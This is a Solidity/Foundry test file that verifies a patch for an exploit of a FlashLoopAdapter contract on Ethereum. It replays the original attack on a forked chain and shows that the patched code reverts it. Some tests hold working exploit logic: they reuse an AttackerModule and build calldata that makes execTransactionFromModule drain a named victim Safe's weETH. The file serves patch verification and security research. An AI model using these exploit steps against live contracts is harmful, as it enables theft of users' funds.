// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

// The PoC's own attack contract (AttackerModule) and the replayed ODOS route, reused unchanged.
import "./FlashLoopAdapter_exp.sol";

// Patch verification for FlashLoopAdapter (Ethereum, October 2026).
//
// The fix (patch/fix.diff): FlashLoopAdapter._swap() first staticcalls
// `swapRouter.isModuleEnabled(address(this))` and reverts with UntrustedRouter() when the router
// answers true, i.e. when the "router" is a Safe (or any module host) that trusts this adapter.
// The adapter can then no longer be steered into calling execTransactionFromModule on a victim.
// The patched runtime in patch/runtime/<address>.hex is the patched source (patch/src/...)
// compiled with the on-chain contract's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2026-10-FlashLoopAdapter_exp --match-path test/FlashLoopAdapter_patch.sol -vv

interface IAdapterFull {
    function open(IFlashLoopAdapter.Params calldata p) external;
    function close(IFlashLoopAdapter.Params calldata p) external;
}

interface ISafeView {
    function isModuleEnabled(address module) external view returns (bool);
}

/// Stand-in flash source / Aave pool for a caller that IS a genuine Safe: every adapter leg except
/// the swap becomes a no-op, exactly as in the PoC's AttackerModule.
contract NoopLegs {
    function flashLoan(address, uint256 assets, bytes calldata data) external {
        IFlashLoopAdapter(0x16bb8B912da187870C23eC6756bB3FAd061283d8).onMorphoFlashLoan(assets, data);
    }

    function supply(address, uint256, address, uint16) external {}
    function borrow(address, uint256, uint256, uint16, address) external {}
}

contract FlashLoopAdapterPatchTest is Test {
    address constant WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
    address constant WEETH = 0xCd5fE23C85820F7B72D0926FC9b05b43E359b7ee;
    address constant ADAPTER = 0x16bb8B912da187870C23eC6756bB3FAd061283d8;
    address constant AAVE_POOL = 0x87870Bca3F3fD6335C3F4ce8392D69350B4fA4E2;
    address constant MORPHO = 0xBBBBBbbBBb9cC5e90e3b3Af64bdAF62C37EEFFCb;
    address constant ODOS = 0x6A000F20005980200259B80c5102003040001068;
    address constant VICTIM1 = 0xCFeDF95a3653a128dFC2E4288758A1a1850D169f;
    address constant VICTIM2 = 0xE3b23E47dF7cD85876aC6cB05BDb9d7cd5b28520;
    address constant VDEBT_WETH = 0xeA51d7853EEFb32b6ee06b1C12E6dcCA88Be0fFE;
    address constant AWEETH = 0xBdfa7b7893081B35Fb54027489e2Bc7A38275129;

    string constant PATCHED_RUNTIME = "patch/runtime/0x16bb8b912da187870c23ec6756bb3fad061283d8.hex";
    // The fork state already holds the original PoC's AttackerModule at this test contract's first
    // CREATE address, so the attacker is deployed with CREATE2 instead.
    bytes32 constant SALT = keccak256("FlashLoopAdapter_patch");

    function setUp() public {
        // same fork, block and timestamp as the PoC (test/FlashLoopAdapter_exp.sol), served offline
        // from anvil_state.json by _shared/run_poc.sh
        vm.createSelectFork("http://127.0.0.1:8545", 26_098_263);
        vm.warp(1_790_867_327);
        vm.roll(26_098_264);
        vm.label(ADAPTER, "FlashLoopAdapter");
        vm.label(VICTIM1, "Victim Safe #1");
        vm.label(VICTIM2, "Victim Safe #2");
    }

    function _applyPatch() internal {
        vm.etch(ADAPTER, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _odos() internal pure returns (bytes memory) {
        return ODOS_CALLDATA;
    }

    /// Control: on the original adapter the PoC's attack empties both Safes and nets ~114.096 WETH.
    function test_vulnerable_exploitDrainsSafes() public {
        uint256 v2Before = IERC20(WEETH).balanceOf(VICTIM2);
        uint256 v1Collateral = IERC20(AWEETH).balanceOf(VICTIM1);
        AttackerModule atk = new AttackerModule{salt: SALT}();
        atk.attack(_odos());

        uint256 profit = IERC20(WETH).balanceOf(address(atk));
        emit log_named_decimal_uint("vulnerable: attacker WETH profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: Victim #2 weETH before", v2Before, 18);
        emit log_named_decimal_uint("vulnerable: Victim #2 weETH after", IERC20(WEETH).balanceOf(VICTIM2), 18);
        emit log_named_decimal_uint("vulnerable: Victim #1 aWeETH before", v1Collateral, 18);
        emit log_named_decimal_uint("vulnerable: Victim #1 aWeETH after", IERC20(AWEETH).balanceOf(VICTIM1), 18);
        assertGt(profit, 100 ether, "vulnerable adapter should be drainable");
        assertEq(IERC20(WEETH).balanceOf(VICTIM2), 0, "Victim #2 emptied");
        assertEq(IERC20(AWEETH).balanceOf(VICTIM1), 0, "Victim #1 collateral withdrawn");
    }

    /// The patched adapter: the same attack reverts at the first malicious swap and nothing moves.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 v2Before = IERC20(WEETH).balanceOf(VICTIM2);
        uint256 v1Collateral = IERC20(AWEETH).balanceOf(VICTIM1);
        uint256 v1Debt = IERC20(VDEBT_WETH).balanceOf(VICTIM1);
        AttackerModule atk = new AttackerModule{salt: SALT}();

        vm.expectRevert(abi.encodeWithSignature("UntrustedRouter()"));
        atk.attack(_odos());

        emit log_named_decimal_uint("patched: attacker WETH", IERC20(WETH).balanceOf(address(atk)), 18);
        emit log_named_decimal_uint("patched: Victim #2 weETH", IERC20(WEETH).balanceOf(VICTIM2), 18);
        emit log_named_decimal_uint("patched: Victim #1 aWeETH", IERC20(AWEETH).balanceOf(VICTIM1), 18);
        emit log_named_decimal_uint("patched: Victim #1 WETH debt", IERC20(VDEBT_WETH).balanceOf(VICTIM1), 18);
        assertEq(IERC20(WETH).balanceOf(address(atk)), 0, "attacker gets nothing");
        assertEq(IERC20(WEETH).balanceOf(address(atk)), 0, "attacker gets no weETH");
        assertEq(IERC20(WEETH).balanceOf(VICTIM2), v2Before, "Victim #2 keeps its weETH");
        assertEq(IERC20(AWEETH).balanceOf(VICTIM1), v1Collateral, "Victim #1 keeps its collateral");
        assertEq(IERC20(VDEBT_WETH).balanceOf(VICTIM1), v1Debt, "Victim #1 position untouched");
    }

    /// Why the fix is in _swap and not only in the caller check: a GENUINE Safe that enabled the
    /// adapter passes isModuleEnabled honestly. Here Victim #1 (a real Safe with the adapter enabled,
    /// standing in for a Safe the attacker deployed and enabled the adapter on) calls open() with
    /// swapRouter = Victim #2.
    function _paramsTargetingVictim2(NoopLegs legs) internal view returns (IFlashLoopAdapter.Params memory p) {
        uint256 bal = IERC20(WEETH).balanceOf(VICTIM2);
        bytes memory execCall = abi.encodeWithSelector(
            ISafe.execTransactionFromModule.selector,
            WEETH,
            uint256(0),
            abi.encodeWithSelector(IERC20.transfer.selector, address(legs), bal),
            uint8(0)
        );
        p = IFlashLoopAdapter.Params({
            op: IFlashLoopAdapter.Op.OPEN,
            provider: IFlashLoopAdapter.Provider.MORPHO,
            providerAddr: address(legs),
            pool: address(legs),
            collateral: WEETH,
            debt: WETH,
            flashAmount: 0,
            swapRouter: VICTIM2,
            swapCalldata: execCall,
            minOut: 0,
            emodeId: 0,
            withdrawAmount: 0
        });
    }

    function test_vulnerable_genuineSafeCanDrainAnotherSafe() public {
        assertTrue(ISafeView(VICTIM1).isModuleEnabled(ADAPTER), "caller is a real Safe with the adapter enabled");
        NoopLegs legs = new NoopLegs{salt: SALT}();
        uint256 v2Before = IERC20(WEETH).balanceOf(VICTIM2);
        IFlashLoopAdapter.Params memory p = _paramsTargetingVictim2(legs);
        vm.prank(VICTIM1);
        IAdapterFull(ADAPTER).open(p);
        emit log_named_decimal_uint("vulnerable: weETH taken from Victim #2 by a genuine Safe caller", IERC20(WEETH).balanceOf(address(legs)), 18);
        assertEq(IERC20(WEETH).balanceOf(address(legs)), v2Before, "the other Safe is drained");
        assertEq(IERC20(WEETH).balanceOf(VICTIM2), 0);
    }

    function test_patched_genuineSafeCannotTargetAnotherSafe() public {
        _applyPatch();
        NoopLegs legs = new NoopLegs{salt: SALT}();
        uint256 v2Before = IERC20(WEETH).balanceOf(VICTIM2);
        IFlashLoopAdapter.Params memory p = _paramsTargetingVictim2(legs);
        vm.prank(VICTIM1);
        vm.expectRevert(abi.encodeWithSignature("UntrustedRouter()"));
        IAdapterFull(ADAPTER).open(p);
        assertEq(IERC20(WEETH).balanceOf(VICTIM2), v2Before, "Victim #2 keeps its weETH");
        assertEq(IERC20(WEETH).balanceOf(address(legs)), 0);
    }

    /// The patched adapter still does its job: Victim #1, as the Safe, closes its leveraged Aave
    /// position through the adapter with a real Morpho flash loan and the real ODOS router.
    function test_patched_safeCanStillCloseWithRealAggregator() public {
        _applyPatch();
        uint256 debt = IERC20(VDEBT_WETH).balanceOf(VICTIM1);
        uint256 collateral = IERC20(AWEETH).balanceOf(VICTIM1);
        uint256 wethBefore = IERC20(WETH).balanceOf(VICTIM1);
        // The replayed ODOS route has a fixed input of 1312.9 weETH, a little more than the Safe's
        // 1306.48 weETH of collateral; top the adapter up so the route can run. The adapter sweeps
        // every leftover back to the Safe at the end of close().
        deal(WEETH, ADAPTER, 6.5 ether);

        IFlashLoopAdapter.Params memory p = IFlashLoopAdapter.Params({
            op: IFlashLoopAdapter.Op.CLOSE,
            provider: IFlashLoopAdapter.Provider.MORPHO,
            providerAddr: MORPHO,
            pool: AAVE_POOL,
            collateral: WEETH,
            debt: WETH,
            flashAmount: debt,
            swapRouter: ODOS,
            swapCalldata: _odos(),
            minOut: debt,
            emodeId: 0,
            withdrawAmount: type(uint256).max
        });
        vm.prank(VICTIM1);
        IAdapterFull(ADAPTER).close(p);

        uint256 gained = IERC20(WETH).balanceOf(VICTIM1) - wethBefore;
        emit log_named_decimal_uint("patched close: debt repaid (WETH)", debt, 18);
        emit log_named_decimal_uint("patched close: collateral withdrawn (aWeETH)", collateral, 18);
        emit log_named_decimal_uint("patched close: WETH swept to the Safe", gained, 18);
        emit log_named_decimal_uint("patched close: weETH dust swept to the Safe", IERC20(WEETH).balanceOf(VICTIM1), 18);
        assertEq(IERC20(VDEBT_WETH).balanceOf(VICTIM1), 0, "debt repaid");
        assertEq(IERC20(AWEETH).balanceOf(VICTIM1), 0, "collateral withdrawn");
        assertGt(gained, 100 ether, "the Safe receives its equity in WETH");
        assertEq(IERC20(WETH).balanceOf(ADAPTER), 0, "adapter keeps no WETH");
        assertEq(IERC20(WEETH).balanceOf(ADAPTER), 0, "adapter keeps no weETH");
    }

    // the PoC's exact weETH -> WETH ODOS route (copied verbatim from test/FlashLoopAdapter_exp.sol,
    // where it is an internal constant of the test contract)
    bytes constant ODOS_CALLDATA =
        hex"e3ead59e000000000000000000000000082738d007001080a00099a000004f3006152085000000000000000000000000cd5fe23c85820f7b72d0926fc9b05b43"
        hex"e359b7ee000000000000000000000000c02aaa39b223fe8d0a0e5c4f27ead9083c756cc20000000000000000000000000000000000000000000000472c25c9f5"
        hex"2a5a000000000000000000000000000000000000000000000000004dc8aab4a21c7cc2ee00000000000000000000000000000000000000000000004e91ce0bca"
        hex"896193c50d080328080c4a2fb689af26cac35e31000000000000000000000000018e3a4d00000000000000000000000000000000000000000000000000000000"
        hex"00000000000000000000000000000000000000000000000010000000000000000000000000000000000000000000000000000000000000000000000000000000"
        hex"00000160000000000000000000000000000000000000000000000000000000000000018000000000000000000000000000000000000000000000000000000000"
        hex"000000000000000000000000000000000000000000000000000000000000000000000cc000000000000000000000000000000000000000000000000000000000"
        hex"000000200000000000000000000000000000000000000000000000000000000000000cc000000000000000000000000000000580000000000000016c00000000"
        hex"0000264800000000000000000000000000000000000000000000056005040144000a000300000000000000000000000000000000000000000000000000000000"
        hex"00000000000000000000000000000000000000000000000000000000000000000000002000000000000000000000000000000000000000000000000000000000"
        hex"000005000000000000000000000000000000018000000000000000cc0000000000000595db74dfdd3bb46be8ce6c33dc9d82777bcfc3ded5000000e0004400a4"
        hex"ff00000b000000000000000000000000000000000000000000000000000000003df0212400000000000000000000000000000000000000000000000000000000"
        hex"000000010000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000009f795fe54"
        hex"3ab990000000000000000000000000000000000000000000000000000000000000000001000000000000000000000000cd5fe23c85820f7b72d0926fc9b05b43"
        hex"e359b7ee000000000000000000000000c02aaa39b223fe8d0a0e5c4f27ead9083c756cc2c02aaa39b223fe8d0a0e5c4f27ead9083c756cc20000006000240000"
        hex"ff00000300000000000000000000000000000000000000000000000000000000a9059cbb0000000000000000000000006a000f20005980200259b80c51020030"
        hex"4000106800000000000000000000000000000000000000000000000b00081caecd968cb1000000000000000000000000000001c000000000000000cc00000000"
        hex"00001cb386f874212335af27c41cdb855c2255543d1499ce000000e0002400000000000700000000000000000000000000000000000000000000000000000000"
        hex"2668dfaa00000000000000000000000000000000000000000000000000000000000000010000000000000000000000000000000000000000000000333e9d981a"
        hex"6434f0000000000000000000000000000000000000000000000000000000000000000001000000000000000000000000082738d007001080a00099a000004f30"
        hex"06152085000000000000000000000000cd5fe23c85820f7b72d0926fc9b05b43e359b7ee000000000000000000000000c02aaa39b223fe8d0a0e5c4f27ead908"
        hex"3c756cc2c02aaa39b223fe8d0a0e5c4f27ead9083c756cc20000002000040000ff00000900000000000000000000000000000000000000000000000000000000"
        hex"d0e30db0c02aaa39b223fe8d0a0e5c4f27ead9083c756cc20000006000240000ff00000300000000000000000000000000000000000000000000000000000000"
        hex"a9059cbb0000000000000000000000006a000f20005980200259b80c510200304000106800000000000000000000000000000000000000000000003891cc99cc"
        hex"3fab8b0000000000000000000000000000000160000000000000012000000000000004c8e592427a0aece92de3edee1f18e0157c058615640000014000840000"
        hex"0000000300000000000000000000000000000000000000000000000000000000c04b8d5900000000000000000000000000000000000000000000000000000000"
        hex"0000002000000000000000000000000000000000000000000000000000000000000000a00000000000000000000000006a000f20005980200259b80c51020030"
        hex"40001068000000000000000000000000000000000000000000000000000000006ac7b181000000000000000000000000000000000000000000000008898b0ba5"
        hex"7b368000000000000000000000000000000000000000000000000000000000000000000100000000000000000000000000000000000000000000000000000000"
        hex"0000002bcd5fe23c85820f7b72d0926fc9b05b43e359b7ee000064c02aaa39b223fe8d0a0e5c4f27ead9083c756cc20000000000000000000000000000000000"
        hex"00000000000000000000000000000000000006c0000000000000000000000000000000c8cd5fe23c85820f7b72d0926fc9b05b43e359b7ee0000006000240000"
        hex"ff00000300000000000000000000000000000000000000000000000000000000a9059cbb00000000000000000000000066a9893cc07d91d95644aedd05d03f95"
        hex"e1dba8af0000000000000000000000000000000000000000000000016c6727e11035000066a9893cc07d91d95644aedd05d03f95e1dba8af0000048002e40224"
        hex"ff00000b0000000000000000000000000000000000000000000000000000000024856bc300000000000000000000000000000000000000000000000000000000"
        hex"00000040000000000000000000000000000000000000000000000000000000000000008000000000000000000000000000000000000000000000000000000000"
        hex"00000001100000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000"
        hex"00000001000000000000000000000000000000000000000000000000000000000000002000000000000000000000000000000000000000000000000000000000"
        hex"00000380000000000000000000000000000000000000000000000000000000000000004000000000000000000000000000000000000000000000000000000000"
        hex"000000800000000000000000000000000000000000000000000000000000000000000003060b0e00000000000000000000000000000000000000000000000000"
        hex"00000000000000000000000000000000000000000000000000000000000000000000000300000000000000000000000000000000000000000000000000000000"
        hex"0000006000000000000000000000000000000000000000000000000000000000000001e000000000000000000000000000000000000000000000000000000000"
        hex"00000260000000000000000000000000000000000000000000000000000000000000016000000000000000000000000000000000000000000000000000000000"
        hex"000000200000000000000000000000007f39c581f595b53c5cb19bd0b3f8da6c935e2ca0000000000000000000000000cd5fe23c85820f7b72d0926fc9b05b43"
        hex"e359b7ee000000000000000000000000000000000000000000000000000000000000006400000000000000000000000000000000000000000000000000000000"
        hex"00000001000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000"
        hex"000000000000000000000000000000000000000000000000000000016c6727e11035000000000000000000000000000000000000000000000000000000000000"
        hex"00000000000000000000000000000000000000000000000000000000000000000000012000000000000000000000000000000000000000000000000000000000"
        hex"000000000000000000000000000000000000000000000000000000000000000000000060000000000000000000000000cd5fe23c85820f7b72d0926fc9b05b43"
        hex"e359b7ee000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000"
        hex"0000000000000000000000000000000000000000000000000000000000000000000000600000000000000000000000007f39c581f595b53c5cb19bd0b3f8da6c"
        hex"935e2ca0000000000000000000000000082738d007001080a00099a000004f300615208500000000000000000000000000000000000000000000000000000000"
        hex"000000000b1a513ee24972daef112bc777a5610d4325c9e7000000c0002400000000000700000000000000000000000000000000000000000000000000000000"
        hex"2668dfaa0000000000000000000000000000000000000000000000000000000000000001000000000000000000000000000000000000000000000001433e7120"
        hex"3e1546b80000000000000000000000000000000000000000000000000000000000000001000000000000000000000000082738d007001080a00099a000004f30"
        hex"061520850000000000000000000000007f39c581f595b53c5cb19bd0b3f8da6c935e2ca0c02aaa39b223fe8d0a0e5c4f27ead9083c756cc20000002000040000"
        hex"ff00000900000000000000000000000000000000000000000000000000000000d0e30db0c02aaa39b223fe8d0a0e5c4f27ead9083c756cc20000006000240000"
        hex"ff00000300000000000000000000000000000000000000000000000000000000a9059cbb0000000000000000000000006a000f20005980200259b80c51020030"
        hex"4000106800000000000000000000000000000000000000000000000192426cf2c560dbe6";
}
